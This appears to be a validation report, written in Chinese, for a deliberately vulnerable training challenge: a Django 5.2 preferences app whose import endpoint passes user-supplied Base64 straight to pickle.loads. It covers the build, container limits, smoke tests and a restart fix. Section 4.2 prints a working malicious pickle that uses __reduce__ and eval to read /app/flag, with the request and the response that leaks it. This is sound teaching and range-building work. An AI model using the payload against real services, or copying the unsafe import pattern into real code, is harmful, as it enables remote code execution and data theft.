# deserialize-python-django 验证报告

> 验证日期：2026-12-29（Asia/Shanghai）
> 验证对象：`challenges/deserialize-python-django`（不安全反序列化：Python 3.12 · Django 5.2 LTS · Gunicorn · pickle）
> 结论：**最终版全部通过**。恶意 pickle 通过 `__reduce__` 调用 `eval` 读取容器内 `/app/flag`，经导入接口在 JSON 响应中返回，随后 `POST /verify` 判定通过；冒烟测试 23/23。测试过程中发现的“重启时只读 flag 文件无法覆盖”问题已修复并重新验证。主实例保留运行于 `http://127.0.0.1:18006`（项目 `cns-deserialize`，容器 `cns-deserialize-app-1`）。

## 1. 环境

| 项目 | 版本 / 值 |
|---|---|
| 宿主机 | Windows 11，工作目录 `C:\Users\吴江涛\Documents\Web安全靶场-题目A` |
| Docker | 29.10.2（Docker Desktop，Linux 容器） |
| Docker Compose | v5.8.1 |
| 基础镜像 | `python:3.12-slim-bookworm`（已实际拉取） |
| 容器内运行环境 | Python **3.12.16**；Django **5.2.20**（LTS）；Gunicorn **27.0.1**；asgiref 3.14.0；sqlparse 0.6.1；packaging 26.4 |
| 构建方式 | 多阶段不需要；`pip install -r requirements.txt`（版本全部锁定） |
| 宿主机测试环境 | Python 3.14.7（仅运行标准库 `scripts/smoke_test.py`）；Windows PowerShell 5.1 |
| 页面 JS 检查 | Node v24.21.0 `--check`（语法检查）+ Edge 无头浏览器首页渲染 |
| 截图 | [`01-workbench-preferences.png`](01-workbench-preferences.png)（Edge 无头浏览器实际渲染） |

## 2. 镜像构建

- 构建命令（按约定端口/项目名）：

  ```powershell
  Set-Location 'C:\Users\吴江涛\Documents\Web安全靶场-题目A\challenges\deserialize-python-django'
  $env:HOST_PORT = '18006'
  docker compose -p cns-deserialize up -d --build
  ```

- 另执行过 `docker compose -p cns-deserialize build --progress plain`，退出码 `BUILD_EXIT=0`。构建日志显示 `COPY`、依赖安装和 `naming to docker.io/cns-range/deserialize-python-django:latest` 全部成功。
- 最终镜像：**`cns-range/deserialize-python-django:latest`**，镜像大小 **251,663,450 字节（`docker images` 显示 252MB）**，最终镜像 ID `101d662688f7`（重建会变化，以实际构建为准）。
- 基础镜像内 Python `3.12.16`、Django `5.2.20`、Gunicorn `27.0.1` 由 `docker run --rm --entrypoint python ...` 实测确认。
- 依赖文件 `src/requirements.txt` 锁定：`Django==5.2.20`、`gunicorn==27.0.1`、`asgiref==3.14.0`、`sqlparse==0.6.1`、`packaging==26.4`。
- 为修复重启问题曾重建镜像并重新创建了容器；本报告数据均来自修复后的最终镜像。

## 3. 启动与资源验证

### 3.1 启动结果

```text
$env:HOST_PORT = '18006'
docker compose -p cns-deserialize up -d --build
...
Container cns-deserialize-app-1 Created
Container cns-deserialize-app-1 Starting
Container cns-deserialize-app-1 Started

$ docker compose -p cns-deserialize ps
NAME                    IMAGE                                        COMMAND                SERVICE   CREATED        STATUS                    PORTS
cns-deserialize-app-1   cns-range/deserialize-python-django:latest   "/app/entrypoint.sh"   app       ...            Up (healthy)              0.0.0.0:18006->8000/tcp, [::]:18006->8000/tcp
```

启动日志（无 flag 值）：

```text
[entrypoint] runtime configuration initialized; starting Gunicorn on 0.0.0.0:8000...
[INFO] Starting gunicorn 27.0.1
[INFO] Listening at: http://0.0.0.0:8000 (1)
[INFO] Using worker: sync
[INFO] Booting worker with pid: 12
[INFO] Control socket listening at /home/range/.gunicorn/gunicorn.ctl
```

- `GET http://127.0.0.1:18006/healthz` → `200 {"status": "UP", "app": "UP"}`。
- 端口映射：`0.0.0.0:18006->8000/tcp, [::]:18006->8000/tcp`。
- 容器最终状态：`running`、`healthy`、`OOMKilled=false`。

### 3.2 运行用户与 flag 文件

```text
$ docker exec cns-deserialize-app-1 id
uid=10001(range) gid=10001(range) groups=10001(range)

$ docker top cns-deserialize-app-1
UID    PID    PPID   CMD
10001  92436  92369  /usr/local/bin/python3.12 /usr/local/bin/gunicorn workbench.wsgi:application --bind 0.0.0.0:8000 --workers 1 ...
10001  93072  92436  /usr/local/bin/python3.12 /usr/local/bin/gunicorn workbench.wsgi:application --bind 0.0.0.0:8000 --workers 1 ...

$ docker exec cns-deserialize-app-1 stat -c 'flag_mode=%a owner=%u:%g path=%n' /app/flag
flag_mode=400 owner=10001:10001 path=/app/flag
dev_flag_txt=removed
FLAG_env_in_pid1=removed
```

- Gunicorn master/worker 均以 uid/gid `10001(range)` 运行。
- `/app/flag` 为 `400`，属主 `10001:10001`；运行用户可读，其他用户不可读。
- 运行时 `/app/flag.txt` 已被 entrypoint 删除；`/proc/1/environ` 中没有 `FLAG` 环境变量。
- 启动日志与访问日志不含 flag 值（对开发默认 flag 的字符串检查结果：`main_log_contains_dev_flag=False`）。

### 3.3 资源限制与内存

`docker inspect` 结果：

```text
User=10001:10001 Memory=536870912 NanoCpus=1000000000 PidsLimit=256
SecurityOpt=[no-new-privileges:true] Restart=no
Image=cns-range/deserialize-python-django:latest
```

即 compose 的 `mem_limit: 512m`、`cpus: 1.0`、`pids_limit: 256`、`no-new-privileges:true`、`restart: "no"`、`user: "10001:10001"` 均已生效。

最终容器重启并运行完整冒烟测试、完成最终自检请求后：

| 指标 | 实测值 |
|---|---|
| cgroup v2 `memory.peak` | **68,157,440 字节 ≈ 65.0 MiB**（限制 536,870,912 字节 = 512 MiB） |
| `docker stats --no-stream`（空闲） | `48.8MiB / 512MiB`，`9.53%`，`pids=3` |
| `memory.events` | `low 0`、`high 0`、`max 0`、`oom 0`、`oom_kill 0`、`oom_group_kill 0` |

结论：512m 限制下运行稳定，无 OOM/重启。单 worker 运行，内存远低于限制。

## 4. 端到端攻击链（最终版镜像）

### 4.1 冒烟测试

命令：

```powershell
Set-Location 'C:\Users\吴江涛\Documents\Web安全靶场-题目A\challenges\deserialize-python-django'
python scripts\smoke_test.py --base-url http://127.0.0.1:18006 --expected-flag "flag{dev_deserialize_python_django_2026}"
```

重启修复后、最终保存的冒烟测试结果：**23/23 通过，退出码 0**。完整输出见 [`smoke-test-output.txt`](smoke-test-output.txt)。

关键输出：

```text
[PASS] healthz returns 200 UP | HTTP 200 {"status": "UP", "app": "UP"}
[PASS] home page renders the Chinese workbench preferences UI | HTTP 200 bytes=30571
[PASS] home page contains no challenge hints, flag form or solution words | business preferences page only
[PASS] home page does not contain the expected flag | no flag in HTML
[PASS] GET /api/preferences returns the default profile | ...
[PASS] flag file is not served by the web application | GET /flag=404 GET /app/flag=404
[PASS] export builds Base64 pickled preferences for the default profile | HTTP 200 export_len=180 decoded_type=dict
[PASS] export encodes submitted custom preferences as a pickled dict | HTTP 200 export_len=164 decoded_type=dict
[PASS] export string does not embed the flag | flag absent from exported data
[PASS] normal import restores the exported preferences | HTTP 200 resultType=dict applied=True
[PASS] import rejects invalid Base64 with 400 | HTTP 400 ...
[PASS] import rejects a non-pickle Base64 payload with 400 | HTTP 400 ...
[PASS] /verify rejects a wrong flag | HTTP 200 {"passed": false}
[PASS] /verify treats a missing flag field as not passed | HTTP 200 {"passed": false}
[PASS] /verify treats an empty flag as not passed | HTTP 200 {"passed": false}
[PASS] malicious pickle executes via __reduce__ and returns a non-dict result | HTTP 200 resultType=str applied=False export_len=108
[PASS] exploit returns the runtime flag from /app/flag | expected=flag{dev_deserialize_python_django_2026} extracted=flag{dev_deserialize_python_django_2026}
[PASS] /verify accepts the flag extracted through the malicious pickle | HTTP 200 {"passed": true}
[PASS] health and normal export/import still work after the exploit | health=200 export=200 import=200 ...
=== RESULT: 23/23 checks passed, 0 failed ===
```

测试脚本仅使用 Python 标准库（`argparse`、`base64`、`json`、`pickle`、`urllib` 等），共 23 项断言，覆盖：健康检查、业务首页与敏感词、页面/健康/偏好接口不泄露 flag、`/flag` 与 `/app/flag` 404、默认/自定义偏好导出及 pickle 解码确认、导出串不含 flag、导出非法值 400、正常导入、非法 Base64/非 pickle/缺失字段 400、`/verify` 错误/缺失/空值 false、真实恶意 pickle 利用、利用得到 flag 与期望值比对、`/verify` 通过该 flag、利用后服务与正常流程仍可用。

### 4.2 真实漏洞利用请求 / 响应摘要

恶意 pickle 构造（在宿主机生成 Base64，未写入镜像或页面）：

```python
class FlagReader:
    def __reduce__(self):
        return (eval, ("open('/app/flag', encoding='utf-8').read()",))

payload = base64.b64encode(pickle.dumps(FlagReader(), protocol=4)).decode("ascii")
```

实际请求（Base64 长度 108）与响应：

```text
POST /api/preferences/import
Content-Type: application/json
{"export":"<108 个字符的恶意 pickle Base64>"}

HTTP 200
{"ok": true, "resultType": "str", "result": "flag{dev_deserialize_python_django_2026}\n", "applied": false}

POST /verify
Content-Type: application/json
{"flag":"flag{dev_deserialize_python_django_2026}"}

HTTP 200
{"passed": true}
```

说明：

- `resultType` 为 `str`、`applied` 为 `false`，表明反序列化返回的不是偏好 dict，但接口仍将字符串结果完整返回给调用者。
- `result` 来自 `eval("open('/app/flag', encoding='utf-8').read()")`，带末尾换行；测试脚本与页面均会 `trim()` 后展示/提交。
- 该请求由真实 HTTP 调用（`scripts/smoke_test.py` 与一次独立的 PowerShell→Python urllib 调用）验证；非模拟、非硬编码。开发默认 flag 的字符串在页面、`/healthz`、`/api/preferences`、正常导出串与 `/verify` 响应中均不存在。
- 正常路径未受破坏：利用后再次运行健康检查与导出/导入，仍返回默认偏好 dict。

### 4.3 页面侧验证范围

- 首页 HTML 已通过 HTTP 获取并断言：包含「偏好设置 · 栖木工作台」标题、`preferences-form`、导出/导入控件；不包含 `反序列化`、`pickle`、`题目`、`题面`、`Hint`、`hint`、`Flag`、`flag{`、`提交 Flag`、`/verify`、`/app/flag`、`靶场`、`分值`、`verifyForm`、`CWE-502` 等字样。
- 页面内联 JavaScript 经 `node --check` 语法检查，退出码 0。
- 本阶段未进行真实浏览器点击自动化；首页已由 Edge 无头浏览器实际渲染并保存为 [`01-workbench-preferences.png`](01-workbench-preferences.png)。页面使用的 `/api/preferences/export` 与 `/api/preferences/import` 接口已实测。

## 5. 自定义 FLAG 双实例隔离

主实例 A（项目 `cns-deserialize`，端口 `18006`，默认 flag）运行期间，使用最终镜像启动实例 B：

```powershell
$env:FLAG = 'flag{custom_deserialize_instance_b_7e4c1a}'
$env:HOST_PORT = '18016'
docker compose -p cns-deserialize-flagcheck up -d --no-build
Remove-Item Env:FLAG, Env:HOST_PORT
```

| 检查 | 实际结果 |
|---|---|
| 实例 B 启动 | 容器 `cns-deserialize-flagcheck-app-1`，端口 `18016->8000`，`healthy` |
| 实例 B 冒烟测试 | `python scripts\smoke_test.py --base-url http://127.0.0.1:18016 --expected-flag "flag{custom_deserialize_instance_b_7e4c1a}"` → **23/23 通过，退出码 0** |
| B 的恶意 pickle 读到 | `flag{custom_deserialize_instance_b_7e4c1a}`（不是开发默认值，说明利用读取的是运行时 `/app/flag`） |
| B 的 `POST /verify`（自定义值） | `{"passed": true}` |
| B 的 `POST /verify`（开发默认值） | `{"passed": false}` |
| A 的 `POST /verify`（B 的自定义值） | `{"passed": false}` |
| A 的 `POST /verify`（开发默认值） | `{"passed": true}` |
| B 执行 `docker compose -p cns-deserialize-flagcheck restart` | 仍恢复 `healthy` |
| 验证后清理 | `docker compose -p cns-deserialize-flagcheck down` 成功（容器与网络已删除）；A 仍为 `healthy` |

这验证了调度核心要求：`FLAG` 以环境变量注入、每个实例独立、flag 未写死、恶意 pickle 读取的是当前实例的运行时值；B 的验证使用最终修复镜像。

## 6. 重启验证与问题修复（重要）

### 6.1 首次重启失败

修复前，执行 `docker compose -p cns-deserialize restart` 后容器变为 `Exited (2)`，健康检查失败，冒烟测试因连接被拒而失败。日志末尾为：

```text
/app/entrypoint.sh: 29: cannot create /app/flag: Permission denied
```

原因：entrypoint 首次运行将 `/app/flag` 设为权限 `400`（属主 `10001` 只读）。同一容器重启时，入口脚本再次用 `printf ... > /app/flag` 直接覆盖该只读文件，shell 打开文件写入需要写权限，因此失败并退出。

### 6.2 修复方案

修改 `docker/entrypoint.sh`：写入新的临时文件（`umask 077`）、`chmod 400`，再用 `mv -f` 原子替换 `/app/flag`。`mv` 只需要 `/app` 目录的写权限（目录属主为 10001），不再需要旧文件的写权限，因此：

- 保留最终文件 `400` 权限与 `10001:10001` 属主；
- 同一容器重启时可以用当前 `FLAG` 安全重写；
- flag 在替换完成前不会暴露为其他权限。

### 6.3 修复后复测

重建最终镜像后执行：

```powershell
$env:HOST_PORT = '18006'
docker compose -p cns-deserialize restart
```

结果：

```text
health_after_restart=healthy
Status=running ExitCode=0 OOMKilled=false
```

再次运行冒烟测试 → **23/23 通过，退出码 0**；`/app/flag` 仍为 `400 / 10001:10001`，`/app/flag.txt` 仍为 removed，PID 1 环境中无 `FLAG`。当前保存的 [`smoke-test-output.txt`](smoke-test-output.txt) 即修复后重启完成时的最终运行输出。此前失败时的临时输出已被最终成功运行覆盖，本报告保留失败原因与修复记录。

## 7. 修复对照验证思路

本次交付的是**故意保留漏洞**的教学版本，没有构建“修复版”镜像；以下为后续制作修复版时的验证思路，**未在本轮执行**：

1. 将 `import_preferences` 替换为 JSON（或带服务端 HMAC 签名的 Base64(JSON)）并做 `isinstance(data, dict)` 与字段白名单校验；删除对不可信数据的 `pickle.loads`。
2. 使用本轮同一恶意 pickle Base64 请求 `POST /api/preferences/import`，预期返回 400（格式/签名不符），服务端无 flag 泄露、无命令执行。
3. 提交正常导出串仍能导入；正常导入/导出、页面、`/healthz`、`/verify` 回归测试保持通过。
4. 在代码与镜像中检查 `pickle.loads` / `pickle.load` / 不安全 `yaml.load` / `marshal.loads` 不再接收外部输入；如内部仍用 pickle，应限定可信数据源并考虑替换。
5. 纵深防御检查：非 root、flag 文件最小权限、进程环境不含 `FLAG`、无敏感挂载、无多余能力；可把 `/verify` 与 flag 移到独立服务，减少应用容器 RCE 的直接收益。
6. 更新冒烟测试：把“漏洞成功利用”的断言改为“恶意 pickle 被拒绝且无泄露”。

修复后，偏好仍可用纯 JSON 表达，导出格式升级为 `v1.<base64(json)>.<hmac>`；这从根因上消除了不可信 pickle 的代码执行能力，而不是仅依赖文件权限或“隐藏 flag”。

## 8. 已知局限与遗留问题

1. **真实 RCE 是故意保留的**：恶意 pickle 可以在应用容器内执行任意代码；本场景只做了非 root、flag 权限 400、清除 `FLAG` 环境变量、无静态目录等基础隔离，不能阻止同权限下的任意文件读取。严禁公网部署。
2. **单 worker**：Gunicorn 只有 1 个 sync worker；恶意 pickle 可造成阻塞/退出，影响该实例可用性。这是反序列化 RCE 的固有风险，符合教学场景定位。
3. **页面交互未做浏览器级点击验证**：本阶段验证了 HTTP/API、HTML 断言、JS 语法检查（Node `--check`）和首页真实浏览器渲染，未在真实浏览器中自动化点击页面流程；操作链路由同一套 API 的实测覆盖。
4. **无持久化**：偏好只保存在浏览器 localStorage；容器无数据库、无卷，`down` 后状态清空；平台通关记录需由平台侧保存。显示名称、主题等设置不会跨实例共享。
5. **flag 生命周期**：同一容器 `restart` 使用当前 `FLAG` 环境值（或已有的 `/app/flag`）重新写入；若需要更换 flag，必须重建容器/重新注入 `FLAG`。entrypoint 会去除 flag 中所有 CR/LF，因此 flag 不应包含换行；`/verify` 比较前会去除候选值首尾空白。
6. **构建依赖网络**：构建阶段需拉取 `python:3.12-slim-bookworm` 与 PyPI 锁定版本包；离线构建需预置镜像与包缓存。运行阶段不访问外网。
7. **镜像 ID/摘要会变**：最终镜像 ID `101d662688f7`、大小 252MB 为本轮构建结果，任何重建都可能产生新 ID/大小。
8. **自定义 FLAG 实例 B 已清理**：仅保留主实例 `cns-deserialize`（18006）运行；B 的验证结果记录在本报告表格中，B 容器/网络已通过 `docker compose -p cns-deserialize-flagcheck down` 删除。
9. **未改动范围**：本次仅修改 `challenges/deserialize-python-django/`；未修改其他场景、`fd/`、`FDtest/`、根目录文档，未执行 Git 提交/推送，未停止其他容器。

## 9. 验证结论清单

- [x] 应用源码完整：Django 5.2 LTS 工程、`requirements.txt` 锁定 Python 3.12 依赖、Gunicorn 启动配置
- [x] 首页中文浅色业务页面，只含偏好设置与配置迁移；无题面/Hint/分值/Flag 表单/敏感词
- [x] 正常流程：偏好 dict → `pickle.dumps` → Base64 导出；导入 Base64 → 直接 `pickle.loads`；非 dict 结果也返回
- [x] 真实漏洞利用：`__reduce__` → `eval` 读取 `/app/flag` → JSON `result` 字符串返回 → `POST /verify` 通过
- [x] flag 仅在运行时 `/app/flag`；页面、健康检查、偏好接口、正常导出、日志均不泄露；静态/Web 路径无法直读
- [x] `/verify` 正确/错误/缺失/空值行为；恒定时间比较；不泄露期望值
- [x] 单容器、端口 8000、compose 默认 `HOST_PORT=8000`、`mem_limit=512m`、cpus/pids/安全选项、非 root uid 10001
- [x] 容器 healthy；项目 `cns-deserialize`、容器 `cns-deserialize-app-1`、宿主测试端口 `18006`、镜像 `cns-range/deserialize-python-django:latest`
- [x] 自动化冒烟测试仅标准库、23 项断言、实际 **23/23 通过**，输出已保存
- [x] 自定义 `FLAG` 实例 B 与主实例双向隔离、B 重启后仍正确，验证后已清理
- [x] 重启问题已发现、修复并复测通过；当前保存的证据来自修复后的最终运行
- [x] 页面截图：首页由 Edge 无头浏览器实际渲染，见 `01-workbench-preferences.png`
